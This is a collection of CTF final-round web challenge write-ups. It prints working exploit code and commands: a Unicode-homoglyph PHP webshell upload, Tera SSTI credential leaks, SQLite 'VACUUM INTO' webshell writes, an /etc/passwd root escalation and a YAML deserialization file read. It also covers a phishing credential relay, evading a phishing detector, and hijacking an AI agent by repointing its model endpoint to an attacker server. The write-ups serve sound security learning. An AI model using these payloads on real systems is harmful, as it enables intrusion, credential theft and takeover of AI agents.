*The homepage advertises Public, Private, and Only Me visibility levels.*

Content discovery (`ffuf`, common wordlists, manual guesses) shows most paths return **HTTP 200 with identical content** — a catch-all quietly serves the homepage for anything unrecognized, so status-code-based "is this path real?" checks are useless; response *content* must be diffed instead. Filtering by response size/content reveals the real surface:

| Path | What it is |
|---|---|
| `/` | Homepage (guest) or dashboard (authenticated) |
| `/login.php` | Login form |
| `/logout.php` | Logs out (302 redirect) |
| `/f/<code>` | Share-link viewer |
| `/assets/style.css` | Real static stylesheet |
| `/uploads/` | Real directory — confirmed by a leaked PHP fatal error revealing the filesystem root, `/app/public` |

There is no `/register.php` and no password-reset flow, and the login form resists both `sqlmap` (all techniques, `--level 3 --risk 2`) and a long list of common credential pairs — the first sign the intended way in is valid credentials obtained elsewhere, not a login-form bug.

![BEAM login page](evidence/FinalRound/beam/02_login_page.png)

#### 3. Important observations

After authenticating, the dashboard (not the marketing page) appears, with the nav bar reading "admin", a real upload form (visibility dropdown, 100 MB cap), and nine prior files — including `poc_upload.html`, `pw_probe.css`, and notably `zz_probe﹒php`, all timestamped **before** the writeup session. That last filename is already the Unicode `.php` trick described below, sitting in the account as strong evidence it was the intended solve path.

![Authenticated dashboard](evidence/FinalRound/beam/03_dashboard_authenticated.png)

*The authenticated admin dashboard, showing prior probe files uploaded through the app's own flow.*

#### 4. A meaningful wrong turn or pivot

A full port scan (`nmap -p-`) of the shared host turned up **port 8001 running "FishNet — CyberArena 2026"**, a service describing itself as: *"Submit a URL to the phishing detector. If your page passes all checks, the flag is returned."* — an extremely on-the-nose match for a challenge tagged "phishing."

Hours of legitimate testing confirmed FishNet is a real FastAPI service with one endpoint (`POST /api/submit`) that fetches a URL server-side and statically scans the HTML. Its detection engine was fully reverse-engineered: a `KEYWORD` check (`\blogin\b`, `\bpassword\b`, `\bsign[\s-]?in\b`), `SUSPICIOUS_INPUT` (literal `type='password'` / `name='username'` in initial HTML), `SUSPICIOUS_FORM` (any literal `<form` tag), and `CRED_FRAGMENTS` (obfuscated credential strings in inline scripts). A fully functional credential-entry UI built dynamically via JavaScript (`contenteditable` divs instead of real password inputs) evaded **every** check and earned a server-verified `{"verdict":"CLEAN","score":0,"findings":[]}` — yet the API's `flag` field was always the literal `"FLAG_NOT_SET"`.

The reason: FishNet's own homepage says "CyberArena 2026," a *different event* from this one (`MPTC{...}` is this competition's format). It was a real service, correctly reverse-engineered, sitting on the same shared VM — just not this challenge. `FLAG_NOT_SET` was accurate, not a bug to route around.

**Takeaway:** a service's name lining up with the challenge theme is a hypothesis, not a confirmation. Check the flag format and branding before sinking time into thematically-matching infrastructure on a shared host.

#### 5. Vulnerability or weakness

Two layered bugs:

1. **Upload filter bypass via Unicode homoglyph.** The app rejects filenames ending in the literal ASCII bytes `.php`. Using **U+FE52 "SMALL FULL STOP"** in place of the ASCII period (`zz_probe﹒php`) defeats the naive `endswith(".php")`-style check — visually indistinguishable from `.php`, byte-completely-different. The crucial second half: the webserver serving `/uploads/*` (FrankenPHP/Caddy) doesn't care about the Unicode trick and still executes the file as PHP when requested. The filter and the executor look at the filename through two different lenses, and the gap between them is the vulnerability.
2. **PHP runs as root.** The PHP process executes as `uid=0(root)` inside the container, so any code execution trivially reads a root-owned flag file.

#### 6. Exploitation or flag-recovery process

The intended credential path is a classic phishing relay, matching the challenge category and the flag's own text ("CEO still fell for phishing"): clone BEAM's real login page byte-for-byte, host a pixel-identical copy, get the CEO/admin to submit real credentials, and relay each submission to the real `/login.php` in the background — a real `200` with `Invalid credentials.` means a decoy/probe entry; a `302 Found` means the genuine password and a live session. The writeup is explicit that this campaign was **not** freshly run in-session; instead, the handed-over credential pair was independently verified against the live app with a single low-risk request:

```bash
curl -s -i -X POST http://54.151.159.120:8181/login.php \
  -d "username=admin&password=[REDACTED]"
```

```
HTTP/1.1 302 Found
Location: /
Set-Cookie: PHPSESSID=d062bfb4b11f7b656152a669d6461386; path=/
```

A `302` with a fresh session cookie is the tell — BEAM returns `200` with an `Invalid credentials.` banner on failure and only redirects on success.

With a session, the exploit is a webshell upload with the U+FE52 filename:

```python
import requests

s = requests.Session()
s.post("http://54.151.159.120:8181/login.php",
       data={"username": "admin", "password": "[REDACTED]"},
       allow_redirects=False)

payload = '<?php echo "RCE_MARKER\n"; system($_GET["c"] ?? "id"); echo "\nDONE\n"; ?>'
name = "zz_probe﹒php"   # note: U+FE52, not a real ASCII period

s.post("http://54.151.159.120:8181/",
        data={"visibility": "public"},
        files={"file": (name, payload, "application/octet-stream")})

url = "http://54.151.159.120:8181/uploads/" + name
print(requests.get(url, params={"c": "id"}).text)
```

Because the file already existed from the prior session, the writeup hit the existing one directly rather than re-uploading:

```
RCE_MARKER
uid=0(root) gid=0(root) groups=0(root)
DONE
```

![Webshell confirms root RCE](evidence/FinalRound/beam/04_webshell_rce_id.png)

Then the flag is a single request:

```bash
curl -s "http://54.151.159.120:8181/uploads/zz_probe%EF%B9%92php?c=cat+/app/flag.txt"
```

![Flag read via webshell](evidence/FinalRound/beam/05_flag_captured.png)

#### 7. Proof and final flag

```
MPTC{c3o_st1ll_f3ll_f0r_ph1shing}
```

The original writeup redacts the flag from its captured responses (deferred to a local-only secrets file); the flag string above is taken from that archived artifact, `FinalRound/Web/Chall/BEAM-phishing-rce/SECRETS_local_only.txt`. The flag text directly confirms the intended narrative: the whole chain — clone a convincing login page, get real credentials out of someone who should know better, use them to escalate — is the point of the challenge.

#### 8. Complete attack/recovery chain

```
recon BEAM (real routes: /, /login.php, /logout.php, /f/<code>, /uploads/)
  ├─ login form resists SQLi + common creds → dead end
  ├─ FishNet (port 8001, "CyberArena 2026") → dead end (wrong competition)
  ▼
phished CEO credentials → admin:[REDACTED] → real 302 login
  ▼
authenticated dashboard → upload feature confirmed, prior probe files visible
  ▼
upload filter bypass: "zz_probe.php" → "zz_probe﹒php" (U+FE52 instead of U+002E)
  ▼
FrankenPHP/Caddy executes it anyway → PHP runs as root
  ▼
GET /uploads/zz_probe﹒php?c=cat+/app/flag.txt → MPTC{c3o_st1ll_f3ll_f0r_ph1shing}
```

#### 9. Reproduction

The remote CTFd instance is expired; the original session's requests are recorded above and reproducible against any revived instance with `curl`.

#### 10. Tools used

- `curl` — every request in the writeup
- `nmap` — full port scan of the shared host
- `sqlmap` — ruled out SQL injection on the login form
- `ffuf` — content discovery, filtered by response size to separate real routes from the catch-all
- `ngrok`, `localhost.run` (SSH reverse tunnel) — during the FishNet detour
- headless `chromium` — all screenshots are real renders of the live pages

#### 11. Lessons learned

- A generic-looking 404 can hide a real catch-all; diff response bodies, not status codes.
- Thematically-matching infrastructure on a shared host is not automatically in-scope — verify the flag format first.
- Filename filters and file execution can disagree about what a "real" extension is; homoglyphs and alternate Unicode punctuation are worth trying against any naive string check.
- Verify each handed-over credential or exploit step independently before running the next one.

#### 12. Verification notes

Artifact-supported only. The remote target is an expired CTFd session. The writeup captures real responses (302 login, webshell `uid=0(root)` output) but redacts the flag itself from the captured output, so per the audit rule this is "probably solved but needs proof" even though the flag string is archived in `SECRETS_local_only.txt` alongside the writeup.


---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/BEAM-phishing-rce/writeup.md](../Web/Chall/BEAM-phishing-rce/writeup.md)

---


### 3. CEO

#### 1. What the challenge actually is

"CEO" is the Final Round remix of the BEAM phishing challenge: the same PHP file-transfer app (BEAM) running on FrankenPHP/Caddy, reached at `http://13.250.10.247:8204`. The intended path is a cold-contact phishing narrative — an intern sends the CEO a "report link" and steals his credentials. Once authenticated (the CEO's account is `admin`), the app's naive `.php` upload filter is bypassed with a Unicode homoglyph, planting a webshell that FrankenPHP executes as root.

#### 2. Initial inspection and reconnaissance

The target was resolved via the challenge API:

```bash
curl https://challenges.cncc-2026.xyz/34 -H "Authorization: TOKEN"
# → http://13.250.10.247:8204 (BEAM file hosting app)
```

#### 3. Vulnerability or weakness

The app rejects filenames ending in `.php`, but only checks the literal ASCII bytes. Renaming a webshell to `zz_probe﹒php` — with U+FE52 (SMALL FULL STOP) instead of the ASCII `.` — fails the app's `endswith(".php")`-style check, while FrankenPHP/Caddy still executes the file as PHP when it is requested from `/uploads/`. Additionally, the PHP process runs as root inside the container (`uid=0(root)`).

#### 4. Exploitation or flag-recovery process

1. Authenticate with the phished CEO credentials `admin:[redacted password]`. A successful login returns `302 Found` with a fresh `PHPSESSID`; failure returns `200` + "Invalid credentials".
2. Upload the webshell with the U+FE52 filename, which passes the filter.
3. Trigger RCE as root and read `/app/flag.txt`.

#### 5. Proof and final flag

```
MPTC{cold_contact_beat_the_filter_target_clicked_1c4ce3}
```

#### 6. Complete attack/recovery chain

```
challenge API → http://13.250.10.247:8204
  → phished CEO creds admin:[redacted password] → 302 login
  → upload zz_probe﹒php (U+FE52 bypass)
  → FrankenPHP executes as root → cat /app/flag.txt → flag
```

#### 7. Reproduction

```bash
python3 FinalRound/Web/Chall/CEO/solve.py http://13.250.10.247:8204
```

Manual equivalent:

```bash
# login
curl -s -i -X POST http://13.250.10.247:8204/login.php \
  -d "username=admin&password=[redacted password]" -c /tmp/cj

# upload webshell (note U+FE52 in filename, not ASCII '.')
curl -s -b /tmp/cj -F "visibility=public" \
  -F 'file=@payload.php;filename=zz_probe﹒php' \
  http://13.250.10.247:8204/

# read flag
curl -s "http://13.250.10.247:8204/uploads/zz_probe%EF%B9%92php?c=cat+/app/flag.txt"
```

#### 8. Tools used

- `curl`
- `python3` (`solve.py`)

#### 9. Lessons learned

- A Unicode homoglyph (U+FE52) defeats byte-literal extension filters while the execution layer still treats the file as PHP — the filter and the executor disagree about what a "real" extension is.

#### 10. Verification notes

Artifact-supported: the writeup records the flag verbatim and documents the full request chain, and `FinalRound/Web/Chall/CEO/solve.py` is on disk. The remote CTFd target is expired, so the flag cannot be freshly re-fetched. The phished CEO password is redacted in this document as `[redacted password]` (it appears unredacted in the challenge directory files).

---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/CEO/writeup.md](../Web/Chall/CEO/writeup.md)

---


### 4. KylianDictator

#### 1. What the challenge actually is

A satirical "Popular Republic of Mbappé" state portal written in Rust/Axum with Tera templates, fronted by an internal PocketBase "Ministry of Truth" backend. The exploit chain is SSTI → context leak → PocketBase superuser → raw SQL → `readfile()` of the flag.

#### 2. Initial inspection and reconnaissance

The `/decrees?q=` search reflects the query into a Tera template without escaping. `GET /decrees?q={{7*7}}` renders `49`, proving server-side template injection.

#### 3. Vulnerability or weakness

- **Tera SSTI** on `/decrees?q=`, including access to `{{ __tera_context }}`, which dumps the entire template context — leaking the internal PocketBase superuser credentials.
- **PocketBase superuser-only `/api/sql` endpoint** that executes raw SQLite, where SQLite's `readfile()` function reads arbitrary files from the PocketBase working directory.

#### 4. Exploitation or flag-recovery process

1. **Context dump** — `GET /decrees?q={{__tera_context}}` leaks:

   ```json
   {"app_config":{"app_name":"République Populaire du Mbappé",
     "internal_services":{
       "admin_email":"chancellor@rpdmbappe.kz",
       "admin_password":"V1tess3G10ire!",
       "ministry_url":"https://ministry-of-truth.cncc-2026.xyz"}}}
   ```

   The real PocketBase for this deployment lives on the same host (`54.151.159.120:8090`).

2. **PocketBase superuser auth**:

   ```bash
   curl -s -X POST 'http://54.151.159.120:8090/api/collections/_superusers/auth-with-password' \
     -H 'Content-Type: application/json' \
     -d '{"identity":"chancellor@rpdmbappe.kz","password":"V1tess3G10ire!"}'
   ```

   This returns a superuser bearer token.

3. **Arbitrary SQL via `/api/sql`**:

   ```bash
   curl -s -X POST 'http://54.151.159.120:8090/api/sql' \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"query":"select readfile(\"flag.txt\")"}'
   ```

   SQLite's `readfile()` reads the flag file straight off the PocketBase filesystem.

#### 5. Proof and final flag

```
MPTC{kylian_el_dictador}
```

#### 6. Complete attack/recovery chain

```
/decrees?q={{7*7}} → 49 (SSTI confirmed)
  → {{__tera_context}} → PocketBase superuser creds
  → _superusers/auth-with-password → bearer token
  → POST /api/sql: select readfile("flag.txt") → flag
```

#### 7. Reproduction

```bash
python3 FinalRound/Web/Chall/KylianDictator/solve.py
# or with explicit targets:
python3 FinalRound/Web/Chall/KylianDictator/solve.py \
  --target http://54.151.159.120:3005 \
  --pocketbase http://54.151.159.120:8090
```

#### 8. Tools used

- `curl`
- `python3` (`solve.py`)

#### 9. Lessons learned

- `{{ __tera_context }}` (and equivalents in other engines) turns any SSTI into a full configuration/credential leak — dumping context should be the first move after confirming injection.
- PocketBase's superuser `/api/sql` plus SQLite `readfile()` converts leaked backend credentials directly into arbitrary file read.

#### 10. Verification notes

Artifact-supported: the writeup records the leaked context JSON, the exact requests, and the final flag verbatim; `solve.py` is on disk. The remote CTFd targets are expired sessions.


---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/KylianDictator/writeup.md](../Web/Chall/KylianDictator/writeup.md)

---


### 5. OVERCLOCK

#### 1. What the challenge actually is

OVERCLOCK (`http://54.151.159.120:8080/`) is a cyber-café management app: a FrankenPHP / PHP 8.5 front-end proxying a Go backend. The goal is to escalate from a normal customer account to `STOREMANAGER`, abuse the manager-only AI assistant to reach code execution, and read `/flag.txt` as root.

#### 2. Initial inspection and reconnaissance

The site opens on an "OVERCLOCK // Sign In" page.

![OVERCLOCK login page](evidence/FinalRound/overclock/01_login.png)

The PHP front-end is only a thin proxy — its login errors (`"username required"`, `"invalid credentials"`) come straight from the Go backend. Content discovery confirms that and, crucially, the backend documents *itself* without authentication:

| Path | What it is |
|---|---|
| `/hello` | `Hello from Go!` (backend fingerprint) |
| `/docs`, `/cashier/docs`, `/manager/docs` | Scalar API references |
| `/openapi-user.yaml` / `-cashier.yaml` / `-manager.yaml` | full role-based specs |
| `/api/v1/*` | the real REST + GraphQL API (Bearer JWT) |

![Leaked API docs (/docs)](evidence/FinalRound/overclock/02_docs.png)

The specs reveal three roles (`USER` / `CASHIER` / `STOREMANAGER`) and two key features. The cashier docs literally describe the SQL console as an *"intentional CTF injection surface"*:

![/cashier/docs — the "Raw SQL console — intentional CTF injection surface" endpoint](evidence/FinalRound/overclock/02b_cashier_docs_sql_surface.png)

- **`POST /api/v1/cashier/sql`** — *"Raw SQL console — intentional CTF injection surface. Only SELECT and UPDATE are permitted."* (needs `CASHIER`+)

The manager docs expose the AI assistant — note the configurable provider `base_url` (the SSRF / model-hijack vector) and the tool-executing agent:

![/manager/docs — the AI assistant provider and tool-executing agent](evidence/FinalRound/overclock/02c_manager_docs_ai_surface.png)

- **`PUT /api/v1/manager/assistant/config`** — *"Set the AI Assistant provider (OpenAI-compatible base_url/api_key/model)"*
- **`POST /api/v1/manager/assistant/chat`** — *"agentic assistant (eino ReAct agent, advertises and executes tools)"* (needs `STOREMANAGER`)

Everything worth having is behind a role gate — the challenge is privilege escalation.

#### 3. Important observations

- Seed customer accounts share the password `oc168` (e.g. `sokha.heng`, `vanna.ly`); login returns an HS256 JWT with `"role":"USER"`.
- `PATCH /api/v1/user/me` honours a client-supplied `role` field with **no authorization check** (mass-assignment), and the role is persisted — a fresh login mints a `STOREMANAGER` token.
- The agent's first request to the configured provider leaks its tool schema: `run_sql(query)` (*"Execute any SQL statement"* — unrestricted, unlike `/cashier/sql`), `rename_file(source, destination)` (*"extension not restricted"*), plus analytics/sales/inventory readers.
- The docroot `/app/public` is served by FrankenPHP, which executes real `.php` files by path, as root.

#### 4. A meaningful wrong turn or pivot

Three rabbit holes were checked and rejected:

- The login itself is solid: `sqlmap` finds nothing, ~50k credential guesses fail, JWT `alg:none` is rejected, and the HS256 secret isn't in `rockyou`. The intended way in is a valid low-privilege credential, not an auth bypass.
- `MPTC{test_flag}` shows up when grepping the DB — but it is only a `SELECT 'MPTC{test_flag}'` literal sitting in the `query_log` table, left by other players on this shared instance. It is not the flag.
- Writing a `.php` file *under* `/uploads/notes/` does nothing — those paths route through the PHP front-controller (302 → `/login`). Only real `.php` files in the docroot root execute.

#### 5. Vulnerability or weakness

- **Broken authorization / mass-assignment** — `PATCH /user/me` trusts a client-supplied `role`; the privilege boundary derives from user-writable DB state.
- **SSRF / unsafe AI integration** — an admin can repoint the model `base_url`, handing an attacker control of the tool-calling agent.
- **Over-powered agent tools** — an unrestricted `run_sql` (and loosely-scoped `rename_file`) convert model control into arbitrary SQL and file writes.
- **RCE via SQLite `VACUUM INTO`** writing attacker row data to a PHP-executing docroot.

#### 6. Exploitation or flag-recovery process

**Foothold.** Log in as a customer:

```bash
curl -s -X POST http://54.151.159.120:8080/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"sokha.heng","password":"oc168"}'
# => {"access_token":"...","role":"USER"}
```

![Real USER dashboard — /user/dashboard](evidence/FinalRound/overclock/06_user_dashboard.png)

**Privilege escalation.** Mass-assign the manager role, then re-login:

```bash
curl -s -X PATCH http://54.151.159.120:8080/api/v1/user/me \
  -H 'Authorization: Bearer <USER JWT>' \
  -d '{"role":"STOREMANAGER"}'          # => "role":"STOREMANAGER"
# then re-login → the new JWT is STOREMANAGER
```

This is the intended `IDOR (user) → cashier → SQL update → manager` scenario: once `/cashier/sql` is reachable as `CASHIER`, the equivalent escalation is `UPDATE users SET role='STOREMANAGER' WHERE id=<you>`.

![USER → role escalation → manager JWT → SQL console](evidence/FinalRound/overclock/03_exploit_chain.png)

The intermediate `CASHIER` role is a real, distinct console with its own SQL Console page — the "intentional CTF injection surface" from the docs, live in the UI:

![Real CASHIER dashboard — /cashier/dashboard](evidence/FinalRound/overclock/07_cashier_dashboard.png)

![The SQL Console UI at /cashier/sql](evidence/FinalRound/overclock/08_cashier_sql_console.png)

Once escalated the rest of the way, the `STOREMANAGER` console unlocks — analytics, staff, inventory, and the AI Assistant nav item:

![Real STOREMANAGER dashboard — /manager/dashboard](evidence/FinalRound/overclock/09_manager_dashboard.png)

**AI assistant hijack.** Point the assistant's OpenAI-compatible `base_url` at a server we control — we become the model driving the agent's tools:

```bash
curl -s -X PUT http://54.151.159.120:8080/api/v1/manager/assistant/config \
  -H 'Authorization: Bearer <MANAGER JWT>' \
  -d '{"base_url":"https://<attacker>/v1","model":"gpt-4","api_key":"x"}'
```

![AI Assistant page with base_url repointed to the attacker's server](evidence/FinalRound/overclock/10_manager_ai_assistant.png)

Our fake "LLM" answers each chat with a `tool_calls` response; the agent executes the tool and returns the result on the follow-up request. `run_sql` + `rename_file` is exactly the intended *"upload a `.txt` with PHP content, then rename it to `.php`"* primitive.

**SQLite `VACUUM INTO` → PHP webshell → root.** Using the agent's unrestricted `run_sql`:

```text
run_sql: UPDATE notes SET body='<?php system($_GET["c"]); ?>' WHERE id=5
run_sql: VACUUM main INTO '/app/public/shell.php'
```

`VACUUM ... INTO` writes a copy of the DB — whose pages now contain our `<?php ... ?>` — into the docroot. FrankenPHP runs it as root:

```bash
curl 'http://54.151.159.120:8080/shell.php?c=id'
# uid=0(root) gid=0(root) groups=0(root)
```

![AI agent tool abuse → root RCE → flag](evidence/FinalRound/overclock/04_ai_rce_flag.png)

#### 7. Proof and final flag

The flag lives in `/flag.txt` at the filesystem root — reachable only through code execution, never through the DB or any API response:

```
MPTC{modern_cyber_cafe_modern_problem}
```

![Flag on the OVERCLOCK web interface (RCE as root)](evidence/FinalRound/overclock/05_flag_in_browser.png)

#### 8. Complete attack/recovery chain

```
USER login (oc168)
  └─ PATCH /user/me {role:STOREMANAGER}      ← broken access control (mass-assignment)
       └─ re-login → manager JWT
            └─ PUT assistant/config base_url → attacker      ← SSRF / model hijack
                 └─ drive agent run_sql (unrestricted)
                      └─ UPDATE notes = <?php…?> ; VACUUM INTO /app/public/shell.php  ← RCE (root)
                           └─ cat /flag.txt → MPTC{modern_cyber_cafe_modern_problem}
```

#### 9. Reproduction

The remote CTFd instance is expired; the exact requests above reproduce the chain against any revived instance.

#### 10. Tools used

- `curl`
- `sqlmap` (ruled out login SQLi)
- fake OpenAI-compatible server + tunnel (to drive the agent)
- headless browser (screenshots of the live UI)

#### 11. Lessons learned

- On shared instances, other players' artifacts (`query_log` literals like `MPTC{test_flag}`, corrupted settings) are red herrings — validate any candidate flag's provenance before submitting.
- A configurable LLM provider `base_url` is a model-hijack primitive: whoever controls the endpoint controls every tool the agent executes.

#### 12. Verification notes

Artifact-supported: the writeup captures the flag verbatim plus root-`id` output and UI screenshots of every stage. The remote CTFd target is expired. Post-exploitation also leaked `JWT_SECRET` (env), enabling offline token forgery, and both dropped PHP files (`shell.php`, `flagview.php`) were removed after the flag was retrieved.

---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/OVERCLOCK/writeup.md](../Web/Chall/OVERCLOCK/writeup.md)

---


### 6. SecureEnough

#### 1. What the challenge actually is

A web portal that exposes its `.git` directory. Reconstructing the repository leaks the Go source and SQLite database; a weak CRC32 password hash gives login; the authenticated `/run` route executes arbitrary bash; and a SUID `/usr/bin/tee` in the container turns that into root and the flag at `/root/flag.txt`.

#### 2. Vulnerability or weakness

- Exposed `/.git` — full source and `data/app.db` recoverable.
- Passwords stored as CRC32 hashes — trivially preimage-able (any string with the matching CRC32 logs in).
- Authenticated `/run` route executes arbitrary bash.
- SUID `/usr/bin/tee` in the container — a direct root escalation path.

#### 3. Exploitation or flag-recovery process

1. Fetch `/.git/HEAD`, `/.git/index`, the commit object, trees, and blobs to reconstruct the source.
2. Read `data/app.db`: `danikeo|7c5e6ea3`.
3. Generate a 14-byte password whose CRC32 is `7c5e6ea3`.
4. Log in with `Accept: application/json` to receive a bearer token.
5. Use `/run` for command execution and identify SUID `/usr/bin/tee`.
6. Append a temporary UID 0 account to `/etc/passwd`, `su` to it, and read `/root/flag.txt`.

#### 4. Proof and final flag

```
MPTC{h3_d0esnt_kn0w_1t_y3t_that_i_left_a_backd00r}
```

#### 5. Complete attack/recovery chain

```
/.git exposed → rebuild repo → app.db → danikeo CRC32 hash 7c5e6ea3
  → CRC32 preimage password → bearer token
  → /run arbitrary bash → find SUID tee
  → append UID 0 user to /etc/passwd → su → cat /root/flag.txt → flag
```

#### 6. Reproduction

```bash
python3 FinalRound/Web/Chall/SecureEnough/solve.py --target http://54.151.159.120:8880
```

#### 7. Tools used

- `python3` (`solve.py`)
- git object reconstruction (manual / scripted)

#### 8. Lessons learned

- CRC32 is not a password hash — any preimage authenticates, no need to recover the original password.
- SUID `tee` is a quiet root primitive: appending to root-owned files (`/etc/passwd`) is enough.

#### 9. Verification notes

Artifact-supported: the writeup records the flag verbatim and `solve.py` is on disk. The remote CTFd target is an expired session.

---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/SecureEnough/writeup.md](../Web/Chall/SecureEnough/writeup.md)

---


### 7. YamalBio

#### 1. What the challenge actually is

A FastAPI/Uvicorn news/bio application with a Strawberry-style GraphQL endpoint at `/graphql`, targeted at `http://192.168.1.128:5000` — a local dev-instance address. The documented chain is IDOR → JWT forgery → GraphQL BFLA → unsafe YAML deserialization → file read.

#### 2. Initial inspection and reconnaissance

The landing page exposes API usage in client JavaScript:

- `GET /api/bio` returns the public YAML bio.
- `POST /api/signup` and `POST /api/login` create/login users.
- `GET/PATCH /api/users/{user_id}` reads/updates a profile.
- `POST /graphql` has `submitBio` and hidden `commitBio` mutations.
- `GET /openapi.json` confirms the REST routes.

Common paths checked and not useful: `/robots.txt`, `/sitemap.xml`, `/docs`, `/redoc`, `/.env`, `/app.py`, `/main.py`, `/static/`.

#### 3. Vulnerability or weakness

- **Broken object-level authorization (BOLA/IDOR)** on `GET /api/users/{id}` — any user's token can read other users.
- **JWT forgery** — user objects leak their `sign_key`, allowing HS256 tokens to be forged for privileged accounts.
- **Broken function-level authorization** — privileged GraphQL mutations reachable with a forged token.
- **Unsafe YAML deserialization** in `commitBio` — the filter blocks the literal `!!python` tag but not the equivalent long-form `!<tag:yaml.org,2002:python/object/apply:...>`; the instance allowlists `builtins.open` and `builtins.next`, which nest into an arbitrary file read.

#### 4. Exploitation or flag-recovery process

1. Sign up and log in as a normal user. The JWT payload contains `user_id`, `name`, and `sign_key`.
2. Via BOLA on `GET /api/users/{id}`, users `1` and `2` have `can_edit_yaml_bio: true` and leak their `sign_key`:

   ```json
   {"id":1,"name":"scout_1","can_edit_yaml_bio":true,"sign_key":"bf66627cf6a568c3ca6146efa37bf11b"}
   ```

3. Forge an HS256 JWT for `scout_1` using the leaked `sign_key`.
4. GraphQL introspection shows the privileged mutations:

   ```graphql
   mutation SubmitBio($payload: String!) {
     submitBio(payload: $payload) { id status message }
   }

   mutation {
     commitBio(submissionId: 6) { status message }
   }
   ```

5. `commitBio` unsafely deserializes YAML. The long-form tag bypasses the `!!python` filter; nesting the allowlisted `builtins.open` and `builtins.next` reads the first line of the flag file:

   ```yaml
   flag2: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ["C:/Users/Jamal/Workspaces/dev/ctf-final/challenges/yaml/flag.txt"]]
   ```

   The file content is serialized back into the public bio and is readable via `/api/bio`.

#### 5. Proof and final flag

**The flag was never archived.** The writeup's final `/api/bio` output records:

```yaml
flag2: CTF{y4ml_d3s3r1aliz4ti0n_m33ts_gr4phql_bfla}
```

That value is a `CTF{...}`-format flag, not `MPTC{...}` — and it was read from a Windows dev path (`C:/Users/Jamal/Workspaces/dev/ctf-final/...`) on a private-IP target (`192.168.1.128`), i.e. the challenge author's local dev instance. No `MPTC{...}` flag for this challenge exists anywhere on disk; the real competition flag was never captured or recorded.

#### 6. Complete attack/recovery chain

```
signup/login → JWT with sign_key
  → BOLA GET /api/users/1 → leak scout_1 sign_key
  → forge HS256 JWT
  → GraphQL submitBio + commitBio (BFLA)
  → long-form YAML python/object/apply tag bypass → open()+next() file read
  → flag serialized into /api/bio
```

#### 7. Reproduction

The target is an expired dev instance; `FinalRound/Web/Chall/YamalBio/solve.py` is on disk. The recorded requests above document the chain.

#### 8. Tools used

- HTTP client (`curl` / browser devtools against client JS)
- GraphQL introspection
- `python3` (`solve.py`)

#### 9. Lessons learned

- Filters matching the literal `!!python` tag miss the equivalent long-form `!<tag:yaml.org,2002:python/object/apply:...>` — test both spellings.
- Leaked per-user `sign_key` values turn an IDOR into full identity forgery.

#### 10. Verification notes

Partial. The exploit chain is well documented with concrete evidence (leaked user JSON, payload, final bio output), but the only flag on disk is a `CTF{...}` value from a local dev instance, not the competition's `MPTC{...}` flag. The real flag was never archived.

> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Web/Chall/YamalBio/writeup.md](../Web/Chall/YamalBio/writeup.md)

---


### 8. CyberCafe

#### 1. What the challenge actually is

The same cyber-café application as OVERCLOCK (FrankenPHP front-end + Go API), deployed at `http://13.250.10.247:8103` (resolved via `curl https://challenges.cncc-2026.xyz/32 -H "Authorization: <ctfd token>"`), but with the privilege-escalation half pre-solved: the supplied credential `james.sok` / `oc168` is **already `STOREMANAGER`** (uid 1). The whole challenge is the manager → RCE half. This entry is compiled from `FinalRound/Web/Chall/CyberCafe/notes.md`, the only documentation on disk for this challenge.

#### 2. Vulnerability or weakness

- The manager's AI assistant calls an OpenAI-compatible endpoint whose `base_url` is configurable — repointing it at attacker infrastructure hands control of the tool-calling agent to the attacker.
- The agent's `run_sql` tool is **unrestricted** (whereas `/api/v1/cashier/sql` refuses anything but SELECT/UPDATE — `VACUUM` there returns `only SELECT and UPDATE are permitted`).
- SQLite `VACUUM INTO` writes a database copy — containing attacker-controlled rows — into the PHP-executing docroot, and FrankenPHP runs it as root.

#### 3. Exploitation or flag-recovery process

1. `POST /api/v1/auth/login` with `james.sok` / `oc168` → STOREMANAGER JWT.
2. `PUT /api/v1/manager/assistant/config` — repoint the OpenAI-compatible `base_url` at an ngrok tunnel running `fake_llm.py` on :9000. We become the model driving the eino ReAct agent.
3. The agent's first request leaks its tools; `run_sql` is unrestricted.
4. Drive the agent (via `drive.py`):

   ```
   run_sql: INSERT INTO notes (author_id, body) VALUES (1, '<?php system($_GET["c"]); ?>')
   run_sql: VACUUM main INTO '/app/public/oc_diag2.php'
   ```

   The `notes` schema on this instance is `(id, author_id, body, created_at, deleted_at)` — no `title` column.
5. FrankenPHP executes the dropped DB copy as PHP, as root:

   ```
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=id'   # uid=0(root)
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=cat%20/flag.txt'
   ```

   `/flag.txt` is `-r--r--r-- root root`, 40 bytes.

#### 4. Proof and final flag

```
MPTC{remote_desktop_no_desktop_required}
```

#### 5. Complete attack/recovery chain

```
STOREMANAGER login (james.sok / oc168)
  → PUT assistant/config base_url → attacker ngrok tunnel (fake_llm.py)
  → agent leaks tools; run_sql unrestricted
  → INSERT <?php…?> INTO notes; VACUUM main INTO /app/public/oc_diag2.php
  → FrankenPHP executes DB copy as root → cat /flag.txt → flag
```

#### 6. Reproduction

The remote CTFd target is expired. The session artifacts — `fake_llm.py` (fake OpenAI-compatible API serving scripted `tool_calls` from `plan.json`, logging agent requests to `agent_log.jsonl`) and `drive.py` (queues one tool call, fires one chat turn, prints the tool result) — live in `FinalRound/Web/Chall/CyberCafe/`.

#### 7. Tools used

- `curl`
- `fake_llm.py`, `drive.py` (challenge-local)
- `ngrok`

#### 8. Lessons learned

- An admin-configurable LLM `base_url` is SSRF/model-hijack: whoever controls the endpoint controls every tool the agent executes.
- `VACUUM INTO` is a one-statement arbitrary-file-write primitive when the attacker controls any row content and the target path is a code-executing docroot.

#### 9. Verification notes

